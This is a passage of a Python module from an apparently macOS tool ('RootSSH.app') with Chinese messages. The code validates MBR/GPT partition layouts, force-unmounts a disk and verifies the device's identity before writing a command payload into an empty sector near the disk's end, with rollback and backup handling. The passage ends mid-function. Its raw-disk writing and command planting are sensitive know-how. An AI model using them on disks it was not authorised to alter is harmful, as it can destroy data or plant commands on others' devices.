        ent_bytes = num * esz
        ent_blocks = (ent_bytes + bps - 1) // bps
        if part_lba < 2 or part_lba > total_blocks - 1 or ent_blocks > (total_blocks - 1) - part_lba:
            res['error'] = 'GPT 主分区项区域越界'; return res
        if first_usable < part_lba + ent_blocks or first_usable > last_usable:
            res['error'] = 'GPT 可用区间字段矛盾'; return res
        if last_usable > total_blocks - 1 - ent_blocks - 1:
            res['error'] = 'GPT 可用区间与备份分区表交叠'; return res
        if _is_zero(hdr[56:72]):
            res['error'] = 'GPT 磁盘 GUID 为空'; return res
        primary_blocks = []
        raw = bytearray()
        for k in range(ent_blocks):
            blk = read_block(part_lba + k)
            if not blk or len(blk) != bps:
                res['error'] = '读 GPT 主分区项失败'; return res
            primary_blocks.append(blk)
            raw.extend(blk)
        if _crc32(raw[:ent_bytes]) != _le32(hdr, 88):
            res['error'] = 'GPT 主分区项 CRC 校验失败'; return res
        pranges = []
        for i in range(num):
            e = raw[i * esz:(i + 1) * esz]
            if len(e) < 128:
                res['error'] = 'GPT 分区项长度不足'; return res
            if _is_zero(e[0:16]):
                if not _is_zero(e[32:48]):
                    res['error'] = 'GPT 空表项残留起始/结束 LBA'; return res
                continue
            s_lba = _le64(e, 32); en_lba = _le64(e, 40)
            if s_lba > en_lba or s_lba < first_usable or en_lba > last_usable or en_lba >= total_blocks:
                res['error'] = 'GPT 分区 #%d 范围无效' % (i + 1); return res
            pranges.append((s_lba * bps, (en_lba + 1) * bps, 'GPT 分区 #%d' % (i + 1)))
        for i in range(len(pranges)):
            for j in range(i + 1, len(pranges)):
                if pranges[i][0] < pranges[j][1] and pranges[j][0] < pranges[i][1]:
                    res['error'] = 'GPT 分区存在交叠'; return res
        meta_ranges = [
            (part_lba * bps, (part_lba + ent_blocks) * bps, '主 GPT 分区项区域'),
            ((total_blocks - 1 - ent_blocks) * bps, total_blocks * bps,
             '备份 GPT 分区表/头区域'),
        ]
        for ps, pe, _ in pranges:
            for ms, me, _ in meta_ranges:
                if ps < me and ms < pe:
                    res['error'] = 'GPT 分区与分区表元数据交叠'; return res
        bak_lba = total_blocks - 1 - ent_blocks
        bak_hdr = read_block(total_blocks - 1)
        berr = _check_gpt_header(bak_hdr, bps, '备份头')
        if berr:
            res['error'] = berr; return res
        b_my = _le64(bak_hdr, 24); b_alt = _le64(bak_hdr, 32)
        b_first = _le64(bak_hdr, 40); b_last = _le64(bak_hdr, 48)
        b_part = _le64(bak_hdr, 72); b_num = _le32(bak_hdr, 80); b_esz = _le32(bak_hdr, 84)
        if (b_my != total_blocks - 1 or b_alt != 1 or b_part != bak_lba
                or b_num != num or b_esz != esz or b_first != first_usable or b_last != last_usable):
            res['error'] = 'GPT 备份头字段与主头矛盾'; return res
        if bak_hdr[56:72] != hdr[56:72]:
            res['error'] = 'GPT 主/备磁盘 GUID 不一致'; return res
        if _le32(bak_hdr, 88) != _le32(hdr, 88):
            res['error'] = 'GPT 主/备分区项 CRC 不一致'; return res
        backup_blocks = []
        backup_raw = bytearray()
        for k in range(ent_blocks):
            blk = read_block(bak_lba + k)
            if not blk or len(blk) != bps:
                res['error'] = '读 GPT 备份分区项失败'; return res
            backup_blocks.append(blk)
            backup_raw.extend(blk)
        if _crc32(backup_raw[:ent_bytes]) != _le32(bak_hdr, 88):
            res['error'] = 'GPT 备份分区项 CRC 校验失败'; return res
        if bytes(backup_raw) != bytes(raw):
            res['error'] = 'GPT 主/备份分区项不一致'; return res
        h = hashlib.sha256()
        for blk in [block0, hdr] + primary_blocks + [bak_hdr] + backup_blocks:
            h.update(blk)
        res.update(valid=True, fingerprint=h.hexdigest(),
                   ranges=[(s, e, False, d) for s, e, d in pranges] +
                          [(s, e, True, d) for s, e, d in meta_ranges])
        return res
    rs = [(a, b, False, 'MBR 分区') for _, _, _, a, b in entries]
    res.update(valid=True, fingerprint=_sha256_hex(block0), ranges=rs)
    return res


def target_region_status(block0: bytes, read_block, total_bytes: int, bps: int,
                         target_off: int, target_len: int):
    """判断目标区间能否被证明不在任何分区/分区表元数据内（纯函数，便于测试）。
    矛盾/越界/残缺布局一律归为未知；目标块已有数据也不空闲。"""
    lay = analyze_layout(block0, read_block, total_bytes, bps)
    if not lay['valid']:
        return False, '分区布局无效/未知（%s），无法证明目标扇区空闲' % lay['error']
    tb = read_block(target_off // bps)
    if not tb or len(tb) != bps:
        return False, '读目标扇区失败（整块不足），无法证明目标扇区空闲'
    t_start, t_end = target_off, target_off + target_len
    for a, b, is_meta, desc in lay['ranges']:
        if a < t_end and t_start < b:
            return False, '目标扇区落在 %s 内' % desc
    if not _is_zero(tb):
        return False, '目标扇区已有数据，无法证明目标扇区空闲'
    return True, '目标扇区位于所有分区/分区表元数据之外且当前为空'


def layout_fingerprint_from_blocks(block0, read_block, total_bytes, bps) -> str:
    lay = analyze_layout(block0, read_block, total_bytes, bps)
    return lay['fingerprint'] if lay['valid'] else ''


def _pread_full(fd: int, n: int, off: int) -> bytes:
    out = bytearray()
    pos = off
    while len(out) < n:
        try:
            chunk = os.pread(fd, n - len(out), pos)
        except OSError:
            return b''
        if not chunk:
            break
        out.extend(chunk)
        pos += len(chunk)
    return bytes(out)


def _layout_from_fd(fd: int, info: dict, override=None):
    bps = int(info['bps'] or 512)
    total = int(info['total_bytes'])
    target_block = None
    if override is not None:
        t_off, in_sector, data = override
        target_block = t_off // bps
    def read_block(n):
        try:
            blk = _pread_full(fd, bps, int(n) * bps)
        except Exception:
            return b''
        if target_block is not None and n == target_block and len(blk) == bps:
            b = bytearray(blk)
            b[in_sector:in_sector + 512] = data[in_sector:in_sector + 512]
            return bytes(b)
        return blk
    block0 = read_block(0)
    return analyze_layout(block0, read_block, total, bps), read_block


def _open_disk_read(info: dict):
    errs = []
    for path in (info['raw'], info['node']):
        try:
            return open(path, 'rb'), errs
        except OSError as e:
            errs.append('%s -> %s(%s)' % (path, _err_text(e), getattr(e, 'errno', None)))
    return None, errs


def _layout_snapshot(info: dict, override=None, read_target=False):
    """按路径只读解析布局；返回 (lay, 当前目标块原始字节或 b'' 或 None)。"""
    f, _ = _open_disk_read(info)
    if f is None:
        return None, b''
    try:
        fd = f.fileno()
        lay, _ = _layout_from_fd(fd, info, override)
        bps = int(info['bps'] or 512)
        sector_off, _, _ = _payload_offset(int(info['total_bytes']), bps)
        tb = _pread_full(fd, bps, sector_off) if read_target else b''
        return lay, tb
    finally:
        try:
            f.close()
        except OSError:
            pass


def _layout_meta_overlap(lay, target_off: int, target_len: int):
    """返回目标区间落入的 GPT 元数据区域描述；没有返回空串。"""
    if not lay or not lay.get('valid'):
        return ''
    t_start, t_end = target_off, target_off + target_len
    for a, b, is_meta, desc in lay['ranges']:
        if is_meta and a < t_end and t_start < b:
            return desc
    return ''


def _target_state_from_layout(lay, target_block: bytes, bps: int, target_off: int,
                              target_len: int):
    """返回 (state, reason)：'idle' | 'occupied' | 'forbidden'。
    先校验目标块整块可读，再判占用；读取失败一律 forbidden 并在卸载/变更前停止。"""
    if lay is None or not lay.get('valid'):
        return 'forbidden', '分区布局无效/未知（%s），无法证明目标扇区空闲' % (
            (lay or {}).get('error') or '无法读取布局')
    if not target_block or len(target_block) != bps:
        return 'forbidden', '读目标扇区失败（整块不足 %d 字节），无法证明目标扇区空闲，已停止' % bps
    t_start, t_end = target_off, target_off + target_len
    for a, b, is_meta, desc in lay['ranges']:
        if a < t_end and t_start < b:
            if is_meta:
                return 'forbidden', ('不支持的布局：目标扇区落在 %s，写入会破坏/恢复 GPT 元数据；'
                                     '本版本禁止覆盖 GPT 元数据，请换用 MBR/非 GPT 专用盘' % desc)
            return 'occupied', '目标扇区落在 %s 内' % desc
    if not _is_zero(target_block):
        return 'occupied', '目标扇区已有数据'
    return 'idle', '目标扇区位于所有分区/分区表元数据之外且当前为空'


def layout_fingerprint(info: dict, override=None) -> str:
    lay, _ = _layout_snapshot(info, override)
    return lay['fingerprint'] if lay and lay.get('valid') else ''


def check_target_idle(dev: str, info: dict = None):
    """只读检查目标扇区能否被证明空闲。返回 (idle, reason)。"""
    info = info or disk_info(dev)
    bps = int(info['bps'] or 512)
    sector_off, _, _ = _payload_offset(int(info['total_bytes']), bps)
    lay, tb = _layout_snapshot(info, read_target=True)
    if lay is None:
        return False, '无法只读打开设备检查分区表'
    state, reason = _target_state_from_layout(lay, tb, bps, sector_off, bps)
    return state == 'idle', reason


# ─────────────────── 卸载 / 关联卷检查 ───────────────────
def _mounted_volumes(diskname: str):
    """从 mount 输出取挂载卷；命令失败返回 None（未知），与确实无挂载区分。"""
    r = _sp.run(['mount'], capture_output=True, text=True)
    if r.returncode != 0:
        return None
    out = r.stdout or ''
    vols = []
    for line in out.splitlines():
        if not line.startswith('/dev/'):
            continue
        node = line.split()[0]
        if node == '/dev/' + diskname or _re.match(r'/dev/%ss\d+' % _re.escape(diskname), node):
            vols.append(node)
    return vols


def _associated_volumes(diskname: str):
    """核对整盘、分区、合成卷（APFSContainerReference 递归）挂载状态；
    任一查询失败返回 None（未知），与确实无挂载区分。"""
    vols = set()
    m = _mounted_volumes(diskname)
    if m is None:
        return None
    vols.update(m)
    try:
        queue = [diskname]
        seen = set()
        while queue:
            cur = queue.pop(0)
            if cur in seen:
                continue
            seen.add(cur)
            r = _sp.run(['diskutil', 'list', '-plist', '/dev/' + cur], capture_output=True)
            if r.returncode != 0:
                return None
            pl = _plist.loads(r.stdout)
            all_disks = pl.get('AllDisks')
            if not isinstance(all_disks, list):
                return None
            for sub in all_disks:
                sub = str(sub)
                rr = _sp.run(['diskutil', 'info', '-plist', '/dev/' + sub], capture_output=True)
                if rr.returncode != 0:
                    return None
                p2 = _plist.loads(rr.stdout)
                mp = p2.get('MountPoint') or ''
                if mp or p2.get('Mounted') is True:
                    vols.add('/dev/' + sub)
                ref = str(p2.get('APFSContainerReference') or '').strip()
                if ref and ref not in seen:
                    queue.append(ref)
    except Exception:
        return None
    return sorted(vols)


def unmount_volumes(dev: str, info: dict = None):
    """卸载整盘所有卷并核对命令退出码与整盘/关联卷挂载状态；查询失败即未知并失败。
    传入 info 时在关联卷查询之后、卸载命令之前做最终身份/唯一性核对，防止查询期间编号复用先卸载 B。"""
    diskname = _base_disk(dev).replace('rdisk', 'disk')
    before = _associated_volumes(diskname)
    if before is None:
        return dict(before=[], after=[], rc=-1, ok=False,
                    msg='无法核对整盘/关联卷挂载状态（mount 或 diskutil 查询失败）')
    if info is not None:
        okd, whyd = _same_device(dev, info)
        if not okd:
            return dict(before=before, after=[], rc=-1, ok=False,
                        msg='卸载前最终身份/唯一性核对失败：%s（已停止，未执行卸载）' % whyd)
    r = _sp.run(['diskutil', 'unmountDisk', 'force', '/dev/' + diskname],
                capture_output=True, text=True)
    after = _associated_volumes(diskname)
    ok = (r.returncode == 0 and after is not None and not after)
    msg = (r.stdout + r.stderr).strip()
    if after is None:
        msg = (msg + '；无法核对卸载后关联卷挂载状态').strip('；')
    return dict(before=before, after=(after or []), rc=r.returncode, ok=ok, msg=msg)


def read_payload(dev: str):
    """读载荷所在的整个扇区，返回 (512 字节载荷区, 设备信息, LBA)。"""
    info = disk_info(dev)
    bps = info['bps'] or 512
    sector_off, in_sector, lba = _payload_offset(info['total_bytes'], bps)
    with open(info['raw'], 'rb') as f:
        f.seek(sector_off)
        buf = f.read(bps)
    if len(buf) != bps:
        raise IOError('读扇区失败（只读到 %d / %d 字节）' % (len(buf), bps))
    return buf[in_sector:in_sector + 512], info, lba


def disk_flags(dev: str) -> dict:
    """从 diskutil info -plist 取可写性与设备类型，用于写盘前预检与失败诊断。"""
    diskname = _base_disk(dev).replace('rdisk', 'disk')
    out = _sp.run(['diskutil', 'info', '-plist', '/dev/' + diskname], capture_output=True)
    try:
        pl = _plist.loads(out.stdout)
    except Exception:
        return {}
    keep = ('Writable', 'WritableMedia', 'WritableVolume', 'ReadOnlyMedia',
            'ReadOnlyVolume', 'VirtualOrPhysical', 'RemovableMedia',
            'Ejectable', 'Internal', 'DeviceBlockSize', 'TotalSize', 'MediaName',
            'Content', 'TimeMachine', 'OSInternalMedia')
    return {k: pl[k] for k in keep if k in pl}


def open_disk_write(info: dict):
    errs = []
    for path in (info['raw'], info['node']):
        try:
            f = open(path, 'r+b')
            return f, path, errs
        except OSError as e:
            errs.append('%s -> %s(%s)' % (path, _err_text(e), getattr(e, 'errno', None)))
    raise PermissionError('两条写盘路径都被拒绝：' + '；'.join(errs))


def tcc_hint(euid: int, errs: dict) -> str:
    if all(v == 'ok' for v in errs.values()):
        return ''
    if euid != 0:
        return ('当前进程 euid=%d，不是 root。整盘设备写打开对非 root 一律返回 '
                'EPERM(1)，请确认提权（输入管理员密码）这一步真的执行了' % euid)
    return ('当前进程 euid=0（已是 root）却仍被 EPERM 拒绝，说明是 macOS 的 TCC 策略拦截，'
            'root 不能绕过。解决：系统设置 → 隐私与安全性 → 完全磁盘访问，'
            '添加 RootSSH.app 并勾选，然后完全退出 App 重开')


def diagnose(dev: str) -> dict:
    info = disk_info(dev)
    flags = disk_flags(dev)
    mounts = _associated_volumes(_base_disk(dev).replace('rdisk', 'disk'))
    euid = os.geteuid()
    probes = {}
    for path in (info['raw'], info['node']):
        try:
            fd = os.open(path, os.O_RDWR)
            os.close(fd)
            probes[path] = 'ok'
        except OSError as e:
            probes[path] = '%s(%s)' % (_err_text(e), getattr(e, 'errno', None))
    return dict(euid=euid, is_root=(euid == 0),
                tcc_hint=tcc_hint(euid, probes),
                device=info['node'], raw=info['raw'], model=info['model'],
                total_bytes=info['total_bytes'], bps=info['bps'],
                sectors=info['sectors'],
                mounted_volumes=(mounts if mounts is not None else None),
                media_id=info.get('media_id') or '',
                writable=flags.get('Writable'), writable_media=flags.get('WritableMedia'),
                read_only_media=flags.get('ReadOnlyMedia'),
                virtual_or_physical=flags.get('VirtualOrPhysical'),
                internal=flags.get('Internal'), ejectable=flags.get('Ejectable'),
                content=flags.get('Content'), time_machine=flags.get('TimeMachine'),
                write_probe=probes)


# ─────────────────── 实际句柄身份核对 / 回退 / 验证 ───────────────────
def _handle_geometry(fd: int):
    """对实际打开的 fd 取块长/块数，返回 (total, bps) 或 None。"""
    import fcntl
    try:
        bps_raw = fcntl.ioctl(fd, 0x40046418, b'\x00' * 4)
        bps = struct.unpack('<I', bps_raw)[0]
        cnt_raw = fcntl.ioctl(fd, 0x40086419, b'\x00' * 8)
        cnt = struct.unpack('<Q', cnt_raw)[0]
        if bps <= 0 or cnt <= 0:
            return None
        return cnt * bps, bps
    except Exception:
        return None


def _same_device(dev: str, info: dict):
    """核对当前设备仍是原设备：必须为 UUID 强身份，介质标识/容量/块长/位置一致。"""
    if (info.get('id_source') or identity_strength(info)) != 'uuid':
        return False, '介质标识不足（缺少 UUID），无法可靠确认原设备'
    ok_u, why_u = _confirm_unique_identity(info)
    if not ok_u:
        return False, why_u
    try:
        cur = disk_info(dev)
    except Exception as e:
        return False, '无法读取设备信息（%s）' % e
    if (cur.get('id_source') or identity_strength(cur)) != 'uuid':
        return False, '当前设备缺少 UUID 强身份'
    cur_id = cur.get('media_id') or media_identity(cur)
    if cur_id != (info.get('media_id') or media_identity(info)):
        return False, '介质标识已变化'
    if int(cur.get('total_bytes') or 0) != int(info.get('total_bytes') or 0):
        return False, '容量已变化'
    if int(cur.get('bps') or 0) != int(info.get('bps') or 0):
        return False, '块长已变化'
    try:
        cur_bps, _, cur_in, cur_lba = _geometry(cur)
        exp_bps, _, exp_in, exp_lba = _geometry(info)
    except Exception as e:
        return False, '几何计算失败（%s）' % e
    if (cur_bps, cur_in, cur_lba) != (exp_bps, exp_in, exp_lba):
        return False, '目标几何已变化'
    return True, ''


def _handle_matches(dev: str, info: dict, fd: int):
    """核对实际打开句柄：强身份+路径 rdev 一致+句柄 ioctl 几何与原盘一致+路径身份一致。"""
    ok, why = _same_device(dev, info)
    if not ok:
        return False, why
    try:
        fst = os.fstat(fd)
        paths_ok = False
        for p in (info.get('raw'), info.get('node')):
            if not p:
                continue
            try:
                st = os.stat(p)
                if st.st_rdev == fst.st_rdev:
                    paths_ok = True
                    break
            except OSError:
                pass
        if not paths_ok:
            return False, '打开句柄与设备路径不一致（可能已换盘）'
    except OSError as e:
        return False, '无法核对句柄设备号（%s）' % e
    hg = _handle_geometry(fd)
    if hg is None:
        return False, '无法从打开的句柄读取几何信息'
    exp_bps, _, exp_in, exp_lba = _geometry(info)
    exp_off = exp_lba * exp_bps
    if hg[1] != exp_bps or hg[0] != int(info['total_bytes']):
        return False, '打开句柄的容量/块长与预期不一致'
    h_off = (hg[0] // 512 - 2) * 512
    h_sector = h_off // hg[1] * hg[1]
    if h_sector != exp_off or (h_off - h_sector) != exp_in:
        return False, '打开句柄的目标位置与预期不一致'
    return True, ''


def _rollback_block_ex(dev: str, info: dict, path: str, sector_off: int, bps: int,
                       orig: bytes, expected_post: bytes, layout_sha: str):
    """返回 (code, msg)：ok=盘面已原文/写回并验证一致；unverified=已写回但无法验证；
    not_run=写回前核对不通过未执行；failed=打开/写入/同步失败。"""
    ok, why = _same_device(dev, info)
    if not ok:
        return 'not_run', '未执行（无法确认原设备身份/几何：%s）' % why
    try:
        f = open(path, 'r+b')
    except OSError as e:
        return 'failed', '失败（打开设备被拒：%s）' % _err_text(e)
    fd = f.fileno()
    err = None
    pre_msg = ''
    cur = b''
    try:
        ok2, why2 = _handle_matches(dev, info, fd)
        if not ok2:
            pre_msg = '未执行（打开后无法确认原设备身份/几何：%s）' % why2
        else:
            lay = _layout_from_fd(fd, info)[0]
            if not lay or not lay.get('valid') or lay['fingerprint'] != layout_sha:
                pre_msg = '未执行（回退前磁盘布局与本次操作时不一致，禁止自动整块回写）'
            else:
                cur = _pread_full(fd, bps, sector_off)
                if len(cur) != bps:
                    pre_msg = '未执行（回退前无法完整读取当前目标块 %d/%d 字节）' % (len(cur), bps)
                elif bytes(cur) == bytes(orig):
                    f.close()
                    return 'ok', '成功（盘面已是原扇区，无需回写）'
                elif bytes(cur) != bytes(expected_post):
                    pre_msg = ('未执行（当前盘面内容与本次操作结果不一致，可能已被外部修改，'
                               '无法确认改动属于本次操作，禁止自动整块回写）')
                else:
                    f.seek(sector_off)
                    f.write(bytes(orig))
                    f.flush()
                    os.fsync(f.fileno())
    except OSError as e:
        err = e
    finally:
        try:
            f.close()
        except OSError as e:
            if err is None:
                err = e
    if pre_msg:
        return 'not_run', pre_msg
    if err is not None:
        return 'failed', '失败（写入/同步/关闭：%s）' % _err_text(err)
    try:
        rf = open(path, 'rb')
    except OSError as e:
        return 'unverified', '已写回但无法验证（回读打开被拒：%s）' % _err_text(e)
    close_err = None
    try:
        ok3, why3 = _handle_matches(dev, info, rf.fileno())
        if not ok3:
            return 'unverified', '已写回但无法验证（回读句柄无法确认原设备身份/几何：%s）' % why3
        rf.seek(sector_off)
        back = rf.read(bps)
    except OSError as e:
        return 'unverified', '已写回但无法验证（回读：%s）' % _err_text(e)
    finally:
        try:
            rf.close()
        except OSError as e:
            close_err = e
    if close_err is not None:
        return 'unverified', '已写回但无法验证（关闭回读句柄失败：%s）' % _err_text(close_err)
    if len(back) != bps:
        return 'unverified', '已写回但无法验证（回读短读 %d/%d 字节）' % (len(back), bps)
    if back != bytes(orig):
        diff = next((i for i in range(bps) if back[i] != orig[i]), -1)
        return 'unverified', '已写回但无法验证（回读第 %d 字节不一致）' % diff
    return 'ok', '成功（已写回原扇区并回读一致）'


def _rollback_block(dev: str, info: dict, path: str, sector_off: int, bps: int,
                    orig: bytes, expected_post: bytes, layout_sha: str) -> str:
    """兼容接口：返回回退说明文本；内部状态由 _rollback_block_ex 明确区分。"""
    return _rollback_block_ex(dev, info, path, sector_off, bps, orig,
                              expected_post, layout_sha)[1]

def _verify_block(dev: str, info: dict, path: str, sector_off: int, bps: int, expected: bytes):
    """核对原设备与打开句柄身份后整块回读；返回空串表示一致，否则失败原因。"""
    try:
        rf = open(path, 'rb')
    except OSError as e:
        return '重新打开失败（%s）' % _err_text(e)
    try:
        ok, why = _handle_matches(dev, info, rf.fileno())
        if not ok:
            return '设备身份/几何无法确认（%s）' % why
        rf.seek(sector_off)
        back = rf.read(bps)
    except OSError as e:
        return '回读失败（%s）' % _err_text(e)
    finally:
        try:
            rf.close()
        except OSError as e:
            return '关闭回读句柄失败（%s）' % _err_text(e)
    if len(back) != bps:
        return '短读（只读到 %d / %d 字节）' % (len(back), bps)
    if back != bytes(expected):
        diff = next((i for i in range(bps) if back[i] != expected[i]), -1)
        return ('第 %d 字节不一致（读出 0x%02x，应为 0x%02x）'
                % (diff, back[diff] if diff >= 0 else 0, expected[diff] if diff >= 0 else 0))
    return ''


def verify_post_state(header, data, cur: bytes, in_sector: int, bps: int) -> str:
    """只接受原始块本身（已是原文）或与原始备份匹配的确切写后块；不按特征猜测。"""
    if len(cur) != bps:
        return '读取当前扇区长度不符（%d/%d 字节）' % (len(cur), bps)
    if bytes(cur) == bytes(data):
        return ''
    if _sha256_hex(cur) != header.get('post_sha256'):
        return ('当前盘面摘要与原始备份写后记录不符（当前 %s，预期 %s），'
                '拒绝恢复；可能已重新分区/被其他数据写入'
                % (_sha256_hex(cur)[:12], str(header.get('post_sha256', ''))[:12]))
    if not _non_target_equal(cur, data, in_sector):
        return '当前盘面非目标邻区与原始备份不一致，拒绝恢复'
    if _sha256_hex(cur[in_sector:in_sector + 512]) != header.get('payload_sha256'):
        return '当前盘面目标区载荷摘要与原始备份记录不一致，拒绝恢复'
    return ''


def _recheck_frozen(dev: str, frozen: dict, expect: dict = None):
    """锁内复核：必须以首次确认的 frozen 身份/几何为基准逐项比对，禁止改用新目标。"""
    cur = validate_target(dev)
    cur_id = cur.get('media_id') or media_identity(cur)
    frozen_id = frozen.get('media_id') or media_identity(frozen)
    diffs = []
    if cur_id != frozen_id:
        diffs.append('介质标识')
    if (cur.get('id_source') or identity_strength(cur)) != 'uuid':
        diffs.append('标识来源')
    if int(cur.get('total_bytes') or 0) != int(frozen.get('total_bytes') or 0):
        diffs.append('容量')
    if int(cur.get('bps') or 0) != int(frozen.get('bps') or 0):
        diffs.append('块长')
    try:
        _, _, cin, clba = _geometry(cur)
        _, _, fin, flba = _geometry(frozen)
        if (cin, clba) != (fin, flba):
            diffs.append('目标位置')
    except Exception:
        diffs.append('几何')
    if diffs:
        raise IdentityMismatch('锁内复核设备身份/几何与首次确认不一致（%s 已变化：%s），'
                               '已结束操作（未修改原盘）。' % ('、'.join(diffs), dev))
    _check_expect(dev, frozen, expect)


def _evaluate_target_fd(fd: int, info: dict):
    bps, sector_off, in_sector, lba = _geometry(info)
    lay, _ = _layout_from_fd(fd, info)
    tb = _pread_full(fd, bps, sector_off)
    state, reason = _target_state_from_layout(lay, tb, bps, sector_off, bps)
    return state, reason, lay, tb


def _remove_new_backup(path: str):
    if not path:
        return ''
    try:
        if os.path.exists(path):
            os.remove(path)
        return ''
    except OSError as e:
        return '删除本次新备份失败（%s）：%s' % (path, e)


def _verify_restored_prev(prev_path: str, prev_bytes: bytes):
    """复核还原后的活动路径仍指向同一文件且内容等于已确认旧备份；失败不删除任何文件。"""
    try:
        with open(prev_path, 'rb') as f:
            got = f.read()
            st_fd = os.fstat(f.fileno())
    except Exception as e:
        return False, '读取还原后活动备份失败：%s' % _err_text(e)
    try:
        st_path = os.stat(prev_path)
    except Exception as e:
        return False, '还原后活动路径已消失或无法读取：%s' % _err_text(e)
    if (st_fd.st_dev, st_fd.st_ino) != (st_path.st_dev, st_path.st_ino):
        return False, '还原后活动路径在读取期间被替换'
    if got != prev_bytes:
        return False, '内容与已确认旧备份不一致（可能被截断/篡改或被替换）'
    return True, ''


def _kept_desc(prev_path, archived_path, new_path):
    kept = []
    if prev_path and os.path.exists(prev_path):
        kept.append('当前活动文件 %s' % prev_path)
    if archived_path and os.path.exists(archived_path):
        kept.append('归档旧备份 %s' % archived_path)
    if new_path and os.path.exists(new_path):
        kept.append('新备份 %s' % new_path)
    return '、'.join(kept) if kept else '现有文件'


def _restore_active_backup_after_rollback(prev_path: str, archived_path: str, new_path: str,
                                           prev_bytes: bytes = None):
    """用同目录原子无覆盖移动还原旧活动备份；读取失败/路径被替换/归属不明时不盲删，保留当前文件与新件。"""
    if archived_path and prev_path:
        if prev_bytes is None:
            return False, ('还原原活动备份失败：缺少已确认的旧备份校验内容；已保留归档旧备份 %s 与'
                           '新备份 %s，请人工核对' % (archived_path, new_path))
        try:
            _rename_noreplace(archived_path, prev_path)
        except FileExistsError:
            return False, ('还原原活动备份失败（目标活动路径已存在，拒绝覆盖 %s）；已保留 %s，请人工核对'
                           % (prev_path, _kept_desc(prev_path, archived_path, new_path)))
        except Exception as e:
            return False, ('还原原活动备份失败（原子移动 %s -> %s 失败：%s）；已保留 %s，请人工核对'
                           % (archived_path, prev_path, _err_text(e),
                              _kept_desc(prev_path, archived_path, new_path)))
        ok, why = _verify_restored_prev(prev_path, prev_bytes)
        if not ok:
            return False, ('还原原活动备份内容校验失败（%s）；已保留 %s，请人工核对；'
                           '不会删除本次新备份' % (why, _kept_desc(prev_path, archived_path, new_path)))
        # 删除本次新备份前再次复核活动路径仍在且未被换件
        ok2, why2 = _verify_restored_prev(prev_path, prev_bytes)
        if not ok2:
            return False, ('还原原活动备份复核失败（%s）；已保留 %s，请人工核对；'
                           '不会删除本次新备份' % (why2, _kept_desc(prev_path, archived_path, new_path)))
    new_data = None
    if new_path:
        try:
            with open(new_path, 'rb') as nf:
                new_data = nf.read()
        except Exception:
            new_data = None
    rem = _remove_new_backup(new_path)
    if rem:
        kept = []
        if prev_path and os.path.exists(prev_path):
            kept.append('原活动备份 %s' % prev_path)
        if new_path and os.path.exists(new_path):
            kept.append('新备份 %s' % new_path)
        return False, rem + ('；已保留 ' + '、'.join(kept) if kept else '') + '，请人工核对'
    if archived_path and prev_path:
        # 删除新件后若活动路径又被外部移除/替换：尽量原样恢复本次新备份并报告失败，绝不谎报成功
        ok3, why3 = _verify_restored_prev(prev_path, prev_bytes)
        if not ok3:
            restore_note = ''
            if new_path and new_data is not None:
                try:
                    with open(new_path, 'wb') as nf:
                        nf.write(new_data)
                        nf.flush()
                        os.fsync(nf.fileno())
                    restore_note = '；已恢复本次新备份 %s' % new_path
                except Exception as re:
                    restore_note = '；且恢复本次新备份失败（%s）' % _err_text(re)
            return False, ('还原原活动备份后活动路径消失或被替换（%s）；%s%s，请人工核对'
                           % (why3, _kept_desc(prev_path, archived_path, new_path), restore_note))
        return True, '已还原并校验原活动备份：%s' % prev_path
    return True, '已删除本次新备份'


def _rollback_backup_state(code: str, msg: str, prev_path: str,
                           archived_path: str, new_path: str,
                           prev_bytes: bytes = None) -> str:
    """按盘面回退的结构化状态决定是否还原活动备份；不使用说明文本判断。"""
    if code == 'ok':
        ok, note = _restore_active_backup_after_rollback(
            prev_path, archived_path, new_path, prev_bytes)
        if ok:
            return msg + '；' + note
        return msg + '；备份还原异常：' + note
    kept = []
    if new_path and os.path.exists(new_path):
        kept.append('新备份 %s' % new_path)
    if archived_path and os.path.exists(archived_path):
        kept.append('归档旧备份 %s' % archived_path)
    if not archived_path and prev_path and os.path.exists(prev_path):
        kept.append('原活动备份 %s' % prev_path)
    label = {'not_run': '回退未执行（盘面状态未知）',
             'unverified': '已写回但无法验证（盘面状态未知）',
             'failed': '回退写入失败（盘面状态未知）'}.get(code, '回退状态未知')
    return msg + '；' + label + ('，已保留 ' + '、'.join(kept) if kept else '') + '，请人工核对'


def _write_locked(dev: str, info: dict, cmd: bytes, allow_dedicated: bool, expect: dict,
                  overwrite_backup: bool, overwrite_candidate=None, overwrite_state=None,
                  overwrite_layout=None):
    bps, sector_off, in_sector, lba = _geometry(info)
    sec = build_payload_sector(cmd)

    # 卸载前：布局/目标状态与目标块快照
    lay, orig_pre = _layout_snapshot(info, read_target=True)
    state, reason = _target_state_from_layout(lay, orig_pre, bps, sector_off, bps)
    if state == 'forbidden':
        raise IOError('%s。已拒绝写入（未修改原盘）；写入=未执行；验证=未执行；回退=不需要'
                      % reason)
    if state == 'occupied' and not allow_dedicated:
        raise IOError('无法证明目标扇区空闲：%s。继续可能覆盖文件内容或分区元数据，'
                      '已拒绝写入（未修改原盘）。请改用专用空盘，或在确认这是已备份的'
                      '专用盘后明确确认。' % reason)
    layout_sha = lay['fingerprint']

    ok, why = _same_device(dev, info)
    if not ok:
        raise IdentityMismatch('卸载前核对设备身份/几何失败：%s，已停止（未卸载未修改）。' % why)
    _check_expect(dev, info, expect)

    um = unmount_volumes(dev, info)
    if not um.get('ok') or um.get('rc') != 0 or um.get('after'):
        msg = um.get('msg') or ''
        raise IOError('卸载卷失败（rc=%s，仍有卷挂载：%s；%s）。已停止写入（未修改原盘）'
                      % (um.get('rc'), ', '.join(um.get('after') or []) or '无', msg[:200]))
    try:
        f, used, _ = open_disk_write(info)
    except PermissionError:
        d = diagnose(dev)
        raise PermissionError(d.get('tcc_hint') or '两条写盘路径都被内核拒绝（见诊断日志）')

    ok, why = _handle_matches(dev, info, f.fileno())
    if not ok:
        try:
            f.close()
        except OSError:
            pass
        raise IdentityMismatch('设备身份/几何与确认时不一致（打开后核对：%s），已取消操作（未修改原盘）。' % why)
    _check_expect(dev, info, expect)

    # 卸载后：用已核实句柄重新核对布局、目标状态与目标块内容（防止卸载前判断过期）
    state2, reason2, lay2, orig = _evaluate_target_fd(f.fileno(), info)
    if lay2 is None or not lay2.get('valid'):
        try:
            f.close()
        except OSError:
            pass
        raise IOError('卸载后无法读取有效分区布局（%s），已中止写入（未修改原盘）' % reason2)
    if state2 == 'forbidden':
        try:
            f.close()
        except OSError:
            pass
        raise IOError('卸载后布局检查：%s。已中止写入（未修改原盘）' % reason2)
    if lay2['fingerprint'] != layout_sha:
        try:
            f.close()
        except OSError:
            pass
